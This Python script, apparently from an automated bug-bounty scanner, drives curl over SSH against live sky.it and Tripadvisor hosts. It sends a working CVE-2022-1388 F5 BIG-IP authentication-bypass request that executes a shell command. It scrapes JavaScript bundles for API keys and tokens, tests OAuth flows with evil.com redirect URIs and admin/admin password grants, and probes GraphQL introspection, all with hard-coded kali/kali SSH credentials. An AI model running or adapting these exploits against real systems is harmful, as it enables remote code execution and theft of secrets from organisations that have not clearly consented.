#!/usr/bin/env python3
"""Verify F5 BigIP CVE-2022-1388 and check Nuclei results."""
import paramiko
import json
import os

def ssh(cmd, timeout=30):
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect('192.168.1.77', 22, 'kali', 'kali', timeout=10)
    _, o, e = c.exec_command(cmd, timeout=timeout)
    try: out = o.read().decode(errors='replace')
    except: out = ""
    try: err = e.read().decode(errors='replace')
    except: err = ""
    c.close()
    return out + err

SKY = "X-Bug-Bounty:agenticscanner"

print("=" * 60)
print("  VERIFICATION & DEEP TESTING")
print("=" * 60)

# ═══════════ F5 BigIP DEEP VERIFICATION ═══════════
print("\n[1] F5 BigIP (agentinterface.sky.it) — Deep Verification")
print("-" * 50)

# Get root page body
print("  [*] Root page body...")
root = ssh(f"curl -sk -H '{SKY}' 'https://agentinterface.sky.it/' 2>/dev/null")
print(f"    Body: {root[:500]}")

# Get full headers 
print("\n  [*] Full headers...")
headers = ssh(f"curl -skI -H '{SKY}' 'https://agentinterface.sky.it/' 2>/dev/null")
print(f"    {headers[:500]}")

# CVE-2022-1388 — Full verification
print("\n  [*] CVE-2022-1388 — Full response with body...")
cve_resp = ssh(
    f"curl -sk -i -H '{SKY}' "
    f"-H 'Connection: X-F5-Auth-Token' -H 'X-F5-Auth-Token: ' "
    f"-H 'Authorization: Basic YWRtaW46' "
    f"-H 'Content-Type: application/json' "
    f"-X POST 'https://agentinterface.sky.it/mgmt/tm/util/bash' "
    f"-d '{{\"command\":\"run\",\"utilCmdArgs\":\"-c id\"}}' 2>/dev/null",
    timeout=15
)
print(f"    Full response:\n{cve_resp[:800]}")

# Also try the iControl REST API endpoints
print("\n  [*] iControl REST endpoints...")
rest_paths = [
    '/mgmt/shared/authn/login',
    '/mgmt/tm/sys/version',
    '/mgmt/tm/ltm/pool',
    '/mgmt/tm/sys/global-settings',
]
for path in rest_paths:
    resp = ssh(f"curl -sk -o /dev/null -w '%{{http_code}}' -H '{SKY}' 'https://agentinterface.sky.it{path}' 2>/dev/null", timeout=10).strip()
    if resp and resp != '000':
        body = ssh(f"curl -sk -H '{SKY}' 'https://agentinterface.sky.it{path}' 2>/dev/null | head -c 300", timeout=10)
        print(f"    {path} -> {resp}: {body[:200]}")

# ═══════════ auth.sky.it DEEP TESTING ═══════════
print("\n\n[2] auth.sky.it — Deep OAuth/Session Testing")
print("-" * 50)

# Full body scan
print("  [*] Checking JavaScript files for API keys/secrets...")
js_urls = ssh(
    f"curl -sL -H '{SKY}' 'https://auth.sky.it' 2>/dev/null | "
    f"grep -oP '(src|href)=\"[^\"]+\\.(js|css)\"' | head -10",
    timeout=15
)
print(f"    JS/CSS files: {js_urls[:400]}")

# Check for API endpoints in JS bundles
if js_urls.strip():
    for line in js_urls.strip().split('\n')[:3]:
        url_part = line.split('"')[1] if '"' in line else ''
        if url_part and '.js' in url_part:
            if not url_part.startswith('http'):
                url_part = f"https://auth.sky.it{url_part}"
            print(f"\n  [*] Scanning JS: {url_part[:80]}...")
            js_content = ssh(
                f"curl -sL -H '{SKY}' '{url_part}' 2>/dev/null | "
                f"grep -oiP '(api[_-]?key|secret|token|password|auth|jwt|bearer|oauth|client_id|client_secret|endpoint|base_url)[\"\\']?\\s*[:=]\\s*[\"\\'][^\"\\']{{5,}}[\"\\']' | head -10",
                timeout=15
            )
            if js_content.strip():
                print(f"    [!!] Potential secrets in JS:\n{js_content[:500]}")

# Test OAuth/OIDC more thoroughly
print("\n  [*] Deep OAuth endpoint testing...")
oauth_tests = [
    ("GET", "https://auth.sky.it/oauth/authorize?response_type=code&client_id=test&redirect_uri=https://evil.com/callback"),
    ("GET", "https://auth.sky.it/oauth/authorize?response_type=token&client_id=test&redirect_uri=https://evil.com/callback"),
    ("POST", "https://auth.sky.it/oauth/token -d 'grant_type=authorization_code&code=test&redirect_uri=https://evil.com'"),
    ("POST", "https://auth.sky.it/oauth/token -d 'grant_type=password&username=admin&password=admin'"),
]
for method, test_url in oauth_tests:
    if method == "GET":
        resp = ssh(f"curl -sI -H '{SKY}' '{test_url}' 2>/dev/null | head -10", timeout=10)
    else:
        url_parts = test_url.split(' -d ')
        resp = ssh(
            f"curl -s -X POST -H '{SKY}' -H 'Content-Type: application/x-www-form-urlencoded' "
            f"-d '{url_parts[1]}' '{url_parts[0]}' 2>/dev/null | head -10",
            timeout=10
        )
    if resp.strip():
        print(f"    {method} {test_url[:70]}")
        print(f"      -> {resp[:200]}")

# ═══════════ abbonamento.sky.it DEEP TEST ═══════════
print("\n\n[3] abbonamento.sky.it — Customer Portal Deep Test")
print("-" * 50)

print("  [*] Page analysis...")
abb_body = ssh(f"curl -sL -H '{SKY}' 'https://abbonamento.sky.it' 2>/dev/null | head -100")
print(f"    Body: {abb_body[:400]}")

# Look for API calls in the page
print("\n  [*] Checking for API endpoints...")
api_refs = ssh(
    f"curl -sL -H '{SKY}' 'https://abbonamento.sky.it' 2>/dev/null | "
    f"grep -oP '(fetch|axios|XMLHttpRequest|ajax|api|endpoint)\\([^)]*\\)' | head -10",
    timeout=15
)
if api_refs.strip():
    print(f"    API references: {api_refs[:300]}")

# JS files
print("  [*] JavaScript analysis...")
js_refs = ssh(
    f"curl -sL -H '{SKY}' 'https://abbonamento.sky.it' 2>/dev/null | "
    f"grep -oP 'src=\"[^\"]+\\.js\"' | head -10",
    timeout=15
)
print(f"    JS files: {js_refs[:400]}")

# ═══════════ NUCLEI RESULTS CHECK ═══════════
print("\n\n[4] Nuclei Results Check")
print("-" * 50)

# Check if nuclei is still running
ps_check = ssh("ps aux | grep nuclei | grep -v grep | head -3")
print(f"  Nuclei process: {ps_check[:200]}")

# Get results so far
nuclei_res = ssh("cat /tmp/nuclei_results.txt 2>/dev/null")
nuclei_log = ssh("tail -20 /tmp/nuclei_log.txt 2>/dev/null")

if nuclei_res.strip():
    print(f"\n  [+] Nuclei findings:\n{nuclei_res[:1500]}")
else:
    print("  No nuclei results yet")
    
if nuclei_log.strip():
    print(f"\n  [*] Nuclei log:\n{nuclei_log[:500]}")

# ═══════════ ADDITIONAL: Tripadvisor GraphQL ═══════════
print("\n\n[5] Tripadvisor GraphQL Deep Testing")
print("-" * 50)

UA = "Mozilla/5.0 (bugcrowd-agenticscanner/1.0; +security-research)"

# Check www.tripadvisor.com for JS-based GraphQL endpoints
print("  [*] Analyzing www.tripadvisor.com for GraphQL...")
gql_discovery = ssh(
    f"curl -sL -H 'User-Agent: {UA}' 'https://www.tripadvisor.com' 2>/dev/null | "
    f"grep -oiP '(graphql|gql|query|mutation|__schema)' | sort -u | head -10",
    timeout=20
)
print(f"    GraphQL references: {gql_discovery[:200]}")

# Try various GraphQL endpoints
gql_endpoints = [
    "https://www.tripadvisor.com/data/graphql/ids",
    "https://www.tripadvisor.com/data/graphql/batched",
    "https://www.tripadvisor.com/graphql",
    "https://www.tripadvisor.com/api/graphql",
    "https://service.platform.tripadvisor.com/graphql",
    "https://service.platform.tripadvisor.com/api/graphql",
]

for ep in gql_endpoints:
    code = ssh(
        f"curl -s -o /dev/null -w '%{{http_code}}' -H 'User-Agent: {UA}' "
        f"-H 'Content-Type: application/json' "
        f"-d '{{\"query\":\"{{__typename}}\"}}' "
        f"'{ep}' 2>/dev/null",
        timeout=10
    ).strip()
    if code and code not in ('000', '404'):
        body = ssh(
            f"curl -s -H 'User-Agent: {UA}' "
            f"-H 'Content-Type: application/json' "
            f"-d '{{\"query\":\"{{__typename}}\"}}' "
            f"'{ep}' 2>/dev/null | head -c 300",
            timeout=10
        )
        print(f"    {ep} -> {code}: {body[:200]}")
        
        if '__typename' in body or 'data' in body:
            # Try introspection
            intro = ssh(
                f"curl -s -H 'User-Agent: {UA}' "
                f"-H 'Content-Type: application/json' "
                f"-d '{{\"query\":\"{{__schema{{queryType{{name}}types{{name kind}}}}}}\"}}' "
                f"'{ep}' 2>/dev/null | head -c 500",
                timeout=10
            )
            if '__schema' in intro:
                print(f"    [!!] INTROSPECTION ENABLED: {ep}")
                print(f"         {intro[:300]}")

# Check Tripadvisor's common data endpoints
print("\n  [*] Tripadvisor data endpoints...")
data_eps = [
    "https://www.tripadvisor.com/data/1.0/batch",
    "https://www.tripadvisor.com/data/1.0/batched",
    "https://www.tripadvisor.com/TypeAheadJson?action=API&query=test&types=geo",
]
for ep in data_eps:
    code = ssh(f"curl -s -o /dev/null -w '%{{http_code}}' -H 'User-Agent: {UA}' '{ep}' 2>/dev/null", timeout=10).strip()
    if code and code in ('200', '301', '302'):
        body = ssh(f"curl -sL -H 'User-Agent: {UA}' '{ep}' 2>/dev/null | head -c 300", timeout=10)
        print(f"    {ep} -> {code}: {body[:200]}")

print("\n\n" + "=" * 60)
print("  ALL TESTS COMPLETE")
print("=" * 60)
